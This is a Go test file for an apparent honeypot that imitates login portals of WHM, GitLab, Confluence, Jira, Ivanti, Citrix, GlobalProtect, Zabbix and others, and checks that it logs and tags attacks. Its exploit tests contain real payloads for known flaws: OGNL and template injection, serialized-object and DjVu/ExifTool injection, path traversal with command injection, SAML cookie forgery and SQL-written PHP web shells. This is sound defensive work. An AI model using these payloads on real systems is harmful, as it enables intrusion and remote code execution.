package web

import (
	"crypto"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/netip"
	"net/url"
	"regexp"
	"slices"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/bait"
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/world"
)

// at is a browser for a name in the zone, as what answers there.
func at(b *browser, name string) *browser {
	x := *b
	x.host = name + ".example.test"
	return &x
}

var linked = regexp.MustCompile(`<link [^>]*href="([^"]+(?:\.css|=default\.css)[^"]*)"`)

// The style sheets that a page asks for are there, and another install's are not the same.
func TestFrontsAreDressed(t *testing.T) {
	b, other := openAs(t, machine("fronts", false), 443), openAs(t, machine("dressed", false), 443)
	for name, page := range map[string]string{"whm": "/", "webmail": "/", "gitlab": "/users/sign_in", "confluence": "/login.action", "jira": "/login.jsp", "sso": "/realms/master/protocol/openid-connect/auth?client_id=account", "ivanti": "/dana-na/auth/url_default/welcome.cgi",
		"citrix": "/vpn/index.html", "globalprotect": "/global-protect/login.esp", "nextcloud": "/index.php/login", "owncloud": "/index.php/login", "zabbix": "/", "adminer": "/"} {
		sheet := func(b *browser) (all string) {
			c := at(b, name)
			for _, m := range linked.FindAllStringSubmatch(c.get(page).body, -1) {
				r := c.get("/" + strings.TrimPrefix(strings.ReplaceAll(m[1], "&amp;", "&"), "/"))
				if r.StatusCode != http.StatusOK || !strings.HasPrefix(r.Header.Get("Content-Type"), "text/css") {
					t.Errorf("%s: %s is %d, %s", name, m[1], r.StatusCode, r.Header.Get("Content-Type"))
				}
				all += r.body
			}
			return all
		}
		one, two := sheet(b), sheet(other)
		if !strings.Contains(one, "{") || one == two || len(one) != len(two) {
			t.Errorf("%s is dressed in %.80q and %.80q", name, one, two)
		}
	}
}

// Each has its own look, takes a password and keeps it, lets somebody in, and says in its own words what is not there.
func TestFronts(t *testing.T) {
	b := openAs(t, machine("fronts", false), 443)
	for _, x := range []struct {
		name, login, title, post, form string
		refused, accepted              int
		says, cookie, inside, shows    string
	}{
		{"whm", "/", "<title>WHM Login</title>", "/login/", "user=root&pass=%s", 401, 301, "The login is invalid.", "whostmgrsession", "", "List Accounts"},
		{"cpanel", "/", "<title>cPanel Login</title>", "/login/", "user=root&pass=%s", 401, 301, "The login is invalid.", "cpsession", "", "File Manager"},
		{"webmail", "/", `"rcversion":1`, "/?_task=login", "_task=login&_action=login&_user=root&_pass=%s", 401, 302, "Login failed.", "roundcube_sessid", "/?_task=mail", "[RESOLVED]"},
		{"gitlab", "/users/sign_in", "Sign in · GitLab", "/users/sign_in", "user[login]=root&user[password]=%s", 200, 302, "Invalid Login or password.", "_gitlab_session", "/", "Projects"},
		{"wiki", "/login.action", "confluence-base-url", "/dologin.action", "os_username=admin&os_password=%s", 200, 302, "Sorry, your username and password are incorrect", "JSESSIONID", "/index.action", "docker login"},
		{"jira", "/login.jsp", "Project Management Software", "/login.jsp", "os_username=admin&os_password=%s", 200, 302, "Sorry, your username and password are incorrect", "JSESSIONID", "/secure/Dashboard.jspa", "issue-link"},
		{"sso", "/realms/master/protocol/openid-connect/auth?client_id=security-admin-console", "Sign in to Keycloak", "/realms/master/login-actions/authenticate", "username=admin&password=%s", 200, 302, "Invalid username or password.", "KEYCLOAK_IDENTITY", "", ""},
		{"ivanti", "/dana-na/auth/url_default/welcome.cgi", "Ivanti Connect Secure", "/dana-na/auth/url_default/login.cgi", "username=admin&password=%s&realm=Users", 302, 302, "welcome.cgi?p=failed", "DSID", "/dana/home/index.cgi", "Terminal Sessions"},
		{"citrix", "/vpn/index.html", "<title>Citrix Gateway</title>", "/cgi/login", "login=nsroot&passwd=%s", 302, 302, "NSC_VPNERR=4001", "NSC_AAAC", "/cgi/setclient?wica", "nsroot"},
		{"globalprotect", "/global-protect/login.esp", "GlobalProtect Portal", "/global-protect/login.esp", "user=admin&passwd=%s", 200, 302, "Authentication failed", "SESSID", "/global-protect/portal/portal.esp", "agent"},
		{"nextcloud", "/index.php/login", "Nextcloud", "/index.php/login", "user=admin&password=%s", 200, 303, "Wrong login or password", "oc", "/index.php/apps/files/", "filename"},
		{"zabbix", "/", "Zabbix SIA", "/index.php", "name=Admin&password=%s&enter=Sign+in", 200, 302, "Incorrect user name or password", "zbx_session", "/zabbix.php?action=dashboard.view", "Global view"},
		{"pma", "/", `name="pma_username"`, "/index.php?route=/", "pma_username=root&pma_password=%s", 200, 302, "Access denied for user", "phpMyAdmin", "/index.php?route=/", "information_schema"},
		{"adminer", "/", "Login - Adminer", "/", "auth[driver]=server&auth[server]=&auth[username]=root&auth[password]=%s&auth[db]=", 403, 302, "Access denied for user", "adminer_sid", "/?username=root", "information_schema"},
	} {
		c := at(b, x.name)
		c.check(c.get(x.login), 200, x.title)
		if r := c.get("/no/such/thing-1", "Accept", "*/*"); r.StatusCode < 400 || strings.Contains(r.body, "nginx/1.24.0") {
			t.Errorf("%s has %d for nothing: %.200q", x.name, r.StatusCode, r.raw)
		}
		bad, good := false, (*reply)(nil)
		for i := 0; i < 12 && good == nil; i++ {
			for range 2 { // the first password is as good as any, and then no other is
				r := c.do("POST", x.post, fmt.Sprintf(x.form, fmt.Sprint("wrong-", i)))
				l := r.of(event.Login)
				if len(l) != 1 || !strings.HasPrefix(l[0].Password, "wrong-") {
					t.Fatalf("%s kept %v", x.name, l)
				}
				if l[0].Data["accepted"] == true {
					good = c.check(r, x.accepted)
					break
				}
				bad = true
				c.check(r, x.refused, x.says)
			}
		}
		if good == nil {
			t.Fatalf("%s lets nobody in", x.name)
		}
		if !bad {
			c.check(c.do("POST", x.post, fmt.Sprintf(x.form, "another")), x.refused, x.says)
		}
		jar := ""
		for _, k := range good.Cookies() {
			if strings.HasPrefix(k.Name, x.cookie) {
				jar = k.Name + "=" + k.Value
			}
		}
		if jar == "" {
			t.Fatalf("%s gives no session: %q", x.name, good.raw)
		}
		if x.inside == "" && x.shows != "" {
			x.inside = good.Header.Get("Location")
		}
		if x.inside != "" {
			c.check(c.get(x.inside, "Cookie", jar), 200, x.shows)
		}
		if ico := c.get("/favicon.ico"); ico.StatusCode != http.StatusOK || len(ico.body) != 1150 {
			t.Errorf("%s: icon %d, %d bytes", x.name, ico.StatusCode, len(ico.body))
		}
	}
}

// The holes that these are known for, as somebody finds them who knows what to send.
func TestFrontHoles(t *testing.T) {
	b := openAs(t, machine("holes 2", false), 443)
	ran := func(r *reply, what string) {
		t.Helper()
		if l := b.commands(r); len(l) != 1 || l[0] != what {
			t.Errorf("ran %q, not %q: %.300q", l, what, r.raw)
		}
	}
	basic := func(s string) string { return "Basic " + base64.StdEncoding.EncodeToString([]byte(s)) }

	// WHM: a session that was refused is told more about itself.
	w := at(b, "whm")
	w.check(w.do("POST", "/login/?login_only=1", "user=root&pass=x1"), 200, `"status":1`) // the first is right
	r := w.check(w.do("POST", "/login/?login_only=1", "user=root&pass=x2"), 401, "invalid_login")
	jar, _, _ := strings.Cut(r.Header.Get("Set-Cookie"), "%2c")
	w.check(w.get("/scripts2/listaccts", "Cookie", jar), 401)
	w.check(w.get("/", "Cookie", jar, "Authorization", basic("root:x\r\nnothing=1")), 200, "WHM Login")
	r = w.check(w.get("/", "Cookie", jar, "Authorization", basic("root:x\r\nhasroot=1\r\ntfa_verified=1\r\nuser=root\r\ncp_security_token=/cpsess1234567890")), 307, "Location: /cpsess1234567890/")
	if !r.tagged("cpanel-session") {
		t.Errorf("nobody noticed: %+v", r.log)
	}
	w.check(w.get("/cpsess1234567890/json-api/version", "Cookie", jar), 200, `{"version":"11.`)
	w.check(w.get("/cpsess1234567899/json-api/version", "Cookie", jar), 403)
	w.check(w.get("/cpsess1234567890/json-api/listaccts?api.version=1", "Cookie", jar), 200, `"acct":[{`, `"result":1`)
	w.check(w.do("POST", "/cpsess1234567890/json-api/passwd?api.version=1", "user=root&password=Zq-new-1", "Cookie", jar), 200, `"result":1`)
	if p, ok := b.d.Access.Current(netip.MustParseAddr("198.51.100.7"), "root"); !ok || p != "Zq-new-1" {
		t.Errorf("root's password is %q", p)
	}
	w.check(w.do("POST", "/cpsess1234567890/json-api/createacct?api.version=1", "username=zqshop&password=Zq-1&domain=zq.example.com", "Cookie", jar), 200, `"result":1`)
	w.check(w.get("/cpsess1234567890/json-api/listaccts?api.version=1", "Cookie", jar), 200, `"domain":"zq.example.com"`)
	ran(w.do("POST", "/cpsess1234567890/execute/Cron/add_line", "command="+quote("id > /tmp/zq")+"&minute=*", "Cookie", jar), "id > /tmp/zq")
	w.check(w.do("POST", "/cpsess1234567890/execute/Fileman/save_file_content", "dir=public_html&file=zq1.php&content="+quote("<?php echo 6*7;"), "Cookie", jar), 200, `"status":1`)
	b.check(b.get("/zq1.php"), 200, "42")

	// Roundcube: what an upload is called is read as an object.
	c := at(b, "webmail")
	r = c.check(c.do("POST", "/?_task=login", "_user=info&_pass=x1"), 302, "Location: ./?_task=mail&_token=")
	jar = strings.SplitN(r.Header.Get("Set-Cookie"), ";", 2)[0]
	file := func(name, body string) (string, string) {
		return "--zq\r\nContent-Disposition: form-data; name=\"_file[]\"; filename=\"" + name + "\"\r\nContent-Type: image/png\r\n\r\n" + body + "\r\n--zq--\r\n", "multipart/form-data; boundary=zq"
	}
	body, ctype := file("a.png", "x")
	ran(c.do("POST", "/?_task=settings&_action=upload&_from="+quote(`edit-!x|O:16:"Crypt_GPG_Engine":1:{S:26:"\00Crypt_GPG_Engine\00_gpgconf";S:4:"id\3b#";}`), body, "Cookie", jar, "Content-Type", ctype), "id;")

	// GitLab: a picture whose note is Perl. The code can be cloned.
	g := at(b, "gitlab")
	body, ctype = file("a.jpg", "AT&TFORM\x00\x00\x03\xafDJVMDIRM(metadata\n\t(Copyright \"\\\n\" . qx{id > /tmp/a} . \\\n\" b \") )")
	r = g.check(g.do("POST", "/uploads/user", body, "Content-Type", ctype), 422, "The change you requested was rejected")
	ran(r, "id > /tmp/a")
	if !r.tagged("gitlab-exiftool") {
		t.Error("nobody noticed")
	}
	var projects []struct{ Path_with_namespace string } //nolint:revive // as the API has it
	if err := json.Unmarshal([]byte(g.check(g.get("/api/v4/projects"), 200).body), &projects); err != nil || len(projects) != 1 {
		t.Fatal(err, projects)
	}
	repo := "/" + projects[0].Path_with_namespace + ".git/"
	head := regexp.MustCompile(`^([0-9a-f]{40})\trefs/heads/main\n`).FindStringSubmatch(g.check(g.get(repo+"info/refs?service=git-upload-pack"), 200).body)
	if head == nil {
		t.Fatal("no main")
	}
	g.check(g.get(repo+"objects/"+head[1][:2]+"/"+head[1][2:]), 200)
	g.check(g.get(repo+"config"), 404)
	g.check(g.get("/api/v4/version"), 401, "401 Unauthorized")
	g.check(g.get("/api/v4/version", "Private-Token", secretsOf(b.d.Machine).GitLab), 200, `"revision"`)

	// Zabbix: whoever writes his own session is who he says.
	z := at(b, "zabbix")
	r = z.check(z.get("/index_sso.php", "Cookie", "zbx_session="+quote(base64.StdEncoding.EncodeToString([]byte(`{"saml_data":{"username_attribute":"Admin"},"sessionid":"","sign":""}`)))), 302, "zabbix.php?action=dashboard.view")
	if !r.tagged("zabbix-saml") {
		t.Error("nobody noticed")
	}
	z.check(z.get("/zabbix.php?action=dashboard.view"), 200, "You must login to view this page.")
	z.check(z.get("/zabbix.php?action=dashboard.view", "Cookie", strings.SplitN(r.Header.Get("Set-Cookie"), ";", 2)[0]), 200, "Global view")
	call := func(method, auth, params string) *reply {
		return z.do("POST", "/api_jsonrpc.php", `{"jsonrpc":"2.0","method":"`+method+`","params":`+params+`,"auth":`+auth+`,"id":1}`, "Content-Type", "application/json-rpc")
	}
	z.check(call("host.get", "null", "{}"), 200, "Not authorised.")
	key := regexp.MustCompile(`"result":"(\w{32})"`).FindStringSubmatch(z.check(call("user.login", "null", `{"user":"Admin","password":"zabbix"}`), 200).body)
	if key == nil {
		t.Fatal("no key")
	}
	auth := `"` + key[1] + `"`
	z.check(call("host.get", auth, "{}"), 200, world.Peers(b.d.Machine)[0].Name)
	z.check(call("script.create", auth, `{"name":"a","command":"echo zq$((6*7))","type":0}`), 200, `"scriptids"`)
	ran(z.check(call("script.execute", auth, `{"scriptid":"4","hostid":"10084"}`), 200, `"value":"zq42"`), "echo zq$((6*7))")

	// ownCloud: the settings of its container, with a password that is right.
	o := at(b, "owncloud")
	page := o.check(o.get("/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php/.css"), 200, "phpinfo()", "OWNCLOUD_ADMIN_USERNAME").body
	pass := regexp.MustCompile(`OWNCLOUD_ADMIN_PASSWORD </td><td class="v">(\w+) `).FindStringSubmatch(page)
	if pass == nil {
		t.Fatal("no password")
	}
	o.check(o.do("PROPFIND", "/remote.php/webdav/", "", "Authorization", basic("admin:"+pass[1])), 207, "<d:multistatus", ".csv")
	o.check(o.do("PUT", "/remote.php/webdav/zq.txt", "hello zq", "Authorization", basic("admin:"+pass[1]), "Content-Type", "text/plain"), 201)
	o.check(o.get("/remote.php/webdav/zq.txt", "Authorization", basic("admin:"+pass[1])), 200, "hello zq")
	o.check(o.do("PROPFIND", "/remote.php/webdav/", "", "Authorization", basic("admin:"+pass[1])), 207, "zq.txt", "<d:getcontentlength>8</d:getcontentlength>")
	o.check(o.do("PROPFIND", "/remote.php/webdav/", ""), 401, `Basic realm="ownCloud"`)
	o.check(o.get("/status.php"), 200, `"versionstring":"10.`, `"edition":"Community","productname":"ownCloud"`)
	if !slices.ContainsFunc(bait.Of(b.d.Machine), func(i bait.Item) bool { return i.Value == pass[1] }) {
		t.Error("nobody will know the password again")
	}

	// The gates of a network.
	i := at(b, "ivanti")
	i.check(i.get("/api/v1/system/system-information"), 403)
	i.check(i.get("/api/v1/totp/user-backup-code/../../system/system-information"), 200, `"software-inventory"`)
	ran(i.check(i.get("/api/v1/totp/user-backup-code/../../license/keys-status/%3becho%20zq$((6*7))%3b"), 200, `"result":"zq42`), "echo zq$((6*7))")
	x := at(b, "citrix")
	mark := ""
	for range 60 {
		if m := regexp.MustCompile(`NSC_AAAC=(\w+)`).FindStringSubmatch(x.check(x.do("POST", "/p/u/doAuthentication.do", "login"), 200, "<InitialValue>").body); m != nil {
			mark = m[1]
			break
		}
	}
	x.check(x.get("/logon/LogonPoint/Authentication/GetUserName", "Cookie", "NSC_AAAC="+mark), 200, secretsOf(b.d.Machine).person)
	x.check(x.get("/logon/LogonPoint/Authentication/GetUserName", "Cookie", "NSC_AAAC="+strings.Repeat("a", 88)), 403)
	p := at(b, "globalprotect")
	p.check(p.get("/global-protect/portal/images/zq.txt"), 404)
	p.do("POST", "/ssl-vpn/hipreport.esp", "", "Cookie", "SESSID=/../../../var/appweb/sslvpndocs/global-protect/portal/images/zq.txt")
	p.check(p.get("/global-protect/portal/images/zq.txt"), 403)
	ran(p.do("POST", "/ssl-vpn/hipreport.esp", "", "Cookie", "SESSID=/../../../opt/panlogs/tmp/device_telemetry/minute/a`id${IFS}-u`"), "id${IFS}-u")

	// Keycloak: a token opens what the realms have.
	k := at(b, "sso")
	k.check(k.get("/admin/realms/master/users"), 401)
	tok := regexp.MustCompile(`"access_token":"([^"]+)"`).FindStringSubmatch(k.check(k.do("POST", "/realms/master/protocol/openid-connect/token", "client_id=admin-cli&grant_type=password&username=admin&password=x1"), 200).body)
	if tok == nil {
		t.Fatal("no token")
	}
	k.check(k.get("/admin/realms/"+b.d.Machine.Story.Slug+"/clients", "Authorization", "Bearer "+tok[1]), 200, `"secret":"`+secretsOf(b.d.Machine).JWT)
	k.check(k.get("/admin/realms/master/users", "Authorization", "Bearer "+tok[1]+"x"), 401)

	// Both databases are the one that MySQL shows on its own port.
	for _, d := range []struct{ name, in, cookie, ask string }{
		{"pma", "pma_username=root&pma_password=x1", "phpMyAdmin", "/index.php?route=/server/sql|sql_query="},
		{"adminer", "auth[driver]=server&auth[username]=root&auth[password]=x1", "adminer_sid", "/?username=root&sql=|query="},
	} {
		v := at(b, d.name)
		b.d.Access.Set(netip.MustParseAddr("198.51.100.7"), "root", "x1")
		r := v.check(v.do("POST", "/", d.in), 302)
		jar := ""
		for _, c := range r.Cookies() {
			if c.Name == d.cookie {
				jar = c.Name + "=" + c.Value
			}
		}
		to, field, _ := strings.Cut(d.ask, "|")
		v.check(v.do("POST", to, field+quote("create database zq_"+d.name), "Cookie", jar), 200)
		v.check(v.do("POST", to, field+quote("show databases"), "Cookie", jar), 200, ">zq_pma", ">"+world.AppDB(b.d.Machine))
		v.check(v.do("POST", to, field+quote("select nothing from nowhere"), "Cookie", jar), 200, "1046")
		v.check(v.do("POST", to, field+quote("select '<?php echo 6*7;' into outfile '/var/www/html/"+d.name+"9.php'"), "Cookie", jar), 200)
		v.check(v.get("/"+d.name+"9.php"), 200, "42")
	}
}

// A page of results is no longer for a query that repeats itself, and says of the server what the server says of itself.
func TestDatabasePages(t *testing.T) {
	b := openAs(t, machine("pages", false), 443)
	b.d.Access.Set(netip.MustParseAddr("198.51.100.7"), "root", "x1")
	enter := func(name, form, cookie string) (*browser, string) {
		c := at(b, name)
		for _, k := range c.check(c.do("POST", "/", form), 302).Cookies() {
			if k.Name == cookie {
				return c, k.Name + "=" + k.Value
			}
		}
		t.Fatal("no session")
		return nil, ""
	}
	part := func(field, value string) (string, string) {
		return "--zq\r\nContent-Disposition: form-data; name=\"" + field + "\"\r\n\r\n" + value + "\r\n--zq--\r\n", "multipart/form-data; boundary=zq"
	}
	pma, one := enter("pma", "pma_username=root&pma_password=x1", "phpMyAdmin")
	adminer, two := enter("adminer", "auth[driver]=server&auth[username]=root&auth[password]=x1", "adminer_sid")
	version, _, _ := strings.Cut(world.MySQL.Version, "-")
	pma.check(pma.get("/", "Cookie", one), 200, "Server version: "+world.MySQL.Version)
	adminer.check(adminer.get("/?username=root", "Cookie", two), 200, "MySQL version: <b>"+version+"</b>")
	for _, x := range []struct {
		c               *browser
		jar, at, fields string
	}{{pma, one, "/index.php?route=/server/sql", "sql_query"}, {pma, one, "/index.php?route=/sql&ajax_request=true", "sql_query"}, {adminer, two, "/?username=root&sql=", "query"}} {
		for what, sql := range map[string]string{"its own text": strings.Repeat("select 1;", 400) + "/*" + strings.Repeat("<", 1<<20) + "*/", "rows": strings.Repeat("select repeat('<',4000) from information_schema.columns;", 100)} {
			body, ctype := part(x.fields, sql)
			if r := x.c.do("POST", x.at, body, "Cookie", x.jar, "Content-Type", ctype); r.StatusCode != http.StatusOK || len(r.body) > longest {
				t.Errorf("%s with %s: %d and %d bytes", x.at, what, r.StatusCode, len(r.body))
			}
		}
	}
	pma.check(pma.do("POST", "/index.php?route=/server/sql", "sql_query="+quote("select 6*7; select 1 from dual where 1=0"), "Cookie", one), 200, "<pre>select 6*7</pre>", "Showing rows 0 - 0 (1 total, Query took 0.", "(i.e. zero rows)")
}

// What Keycloak signs is right by the key that it gives, and a token can be had again for the other one.
func TestKeycloakSigns(t *testing.T) {
	k := at(openAs(t, machine("signs", false), 443), "sso")
	var realm struct {
		Key string `json:"public_key"`
	}
	var set struct{ Keys []struct{ N string } }
	var got struct {
		Access  string `json:"access_token"`
		Refresh string `json:"refresh_token"`
	}
	read := func(r *reply, v any) {
		t.Helper()
		if err := json.Unmarshal([]byte(k.check(r, 200).body), v); err != nil {
			t.Fatal(err)
		}
	}
	read(k.get("/realms/master"), &realm)
	read(k.get("/realms/master/protocol/openid-connect/certs"), &set)
	der, _ := base64.StdEncoding.DecodeString(realm.Key)
	pub, err := x509.ParsePKIXPublicKey(der)
	key, ok := pub.(*rsa.PublicKey)
	if err != nil || !ok || len(set.Keys) != 1 || url64.EncodeToString(key.N.Bytes()) != set.Keys[0].N {
		t.Fatalf("%q: %v", realm.Key, err)
	}
	const to = "/realms/master/protocol/openid-connect/token"
	read(k.do("POST", to, "client_id=admin-cli&grant_type=password&username=admin&password=x1"), &got)
	for range 2 {
		i := strings.LastIndexByte(got.Access, '.')
		mark, _ := url64.DecodeString(got.Access[i+1:])
		sum := sha256.Sum256([]byte(got.Access[:i]))
		if err := rsa.VerifyPKCS1v15(key, crypto.SHA256, sum[:], mark); err != nil {
			t.Error(err)
		}
		k.check(k.get("/admin/realms/master", "Authorization", "Bearer "+got.Access), 200, `"realm":"master"`)
		k.check(k.get("/admin/realms/master/users/count", "Authorization", "Bearer "+got.Refresh), 401)
		read(k.do("POST", to, "client_id=admin-cli&grant_type=refresh_token&refresh_token="+got.Refresh), &got)
	}
	k.check(k.do("POST", to, "client_id=account&grant_type=refresh_token&refresh_token="+got.Refresh), 400, "invalid_grant")
}

// The wiki has one of two holes, and Jira both of its own.
func TestAtlassianHoles(t *testing.T) {
	older, newer := false, false
	for n := 0; n < 40 && (!older || !newer); n++ {
		b := at(openAs(t, machine(fmt.Sprint("wiki ", n), false), 443), "confluence")
		was := &older
		if !strings.Contains(b.get("/login.action").body, `content="7.13.`) {
			was = &newer
		}
		if *was {
			continue
		}
		*was = true
		const run = `(#a=@java.lang.Runtime@getRuntime().exec("id"),@com.opensymphony.webwork.ServletActionContext@getResponse().setHeader("X-Cmd-Response",#a))`
		if was == &older {
			r := b.check(b.get("/%24%7B"+url.PathEscape(run)+"%7D/"), 302, "X-Cmd-Response: uid=")
			if !r.tagged("confluence-ognl") {
				t.Error("nobody noticed")
			}
			continue
		}
		b.check(b.do("POST", "/template/aui/text-inline.vm", "label=x&name=zq1"), 200, "Empty{name='zq1'}")
		b.check(b.do("POST", "/template/aui/text-inline.vm", "label="+quote(`\u0027+#request.get(\u0027.KEY\u0027).findValue(#parameters.x,{})+\u0027`)+"&x="+quote(run)), 302, "X-Cmd-Response: uid=")
		b.check(b.get("/setup/setupadministrator-start.action"), 200, "Setup is already complete")
		b.check(b.get("/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=0"), 200, "success")
		b.check(b.get("/setup/setupadministrator-start.action"), 200, "Please configure the system administrator account")
		b.check(b.do("POST", "/setup/setupadministrator.action", "username=zq&fullName=zq&email=zq%40example.com&password=pw-1&confirm=pw-1&setup-next-button=Next"), 200, "Setup Successful")
		b.check(b.do("POST", "/dologin.action", "os_username=zq&os_password=pw-1"), 302)
	}
	j := at(openAs(t, machine("jira", false), 443), "jira")
	j.check(j.get("/s/zq/_/;/WEB-INF/web.xml"), 200, "<web-app")
	j.check(j.get("/s/zq/_/;/WEB-INF/none"), 404)
	j.check(j.get("/rest/api/2/serverInfo"), 200, `"deploymentType":"Server"`)
	r := j.check(j.do("POST", "/secure/ContactAdministrators.jspa", "from=a%40example.com&details=x&subject="+quote(`$i18n.getClass().forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec('id').waitFor()`)), 200, "Your message has been sent")
	if l := j.commands(r); len(l) != 1 || l[0] != "id" {
		t.Errorf("ran %q", l)
	}
}

func quote(s string) string { return url.QueryEscape(s) }
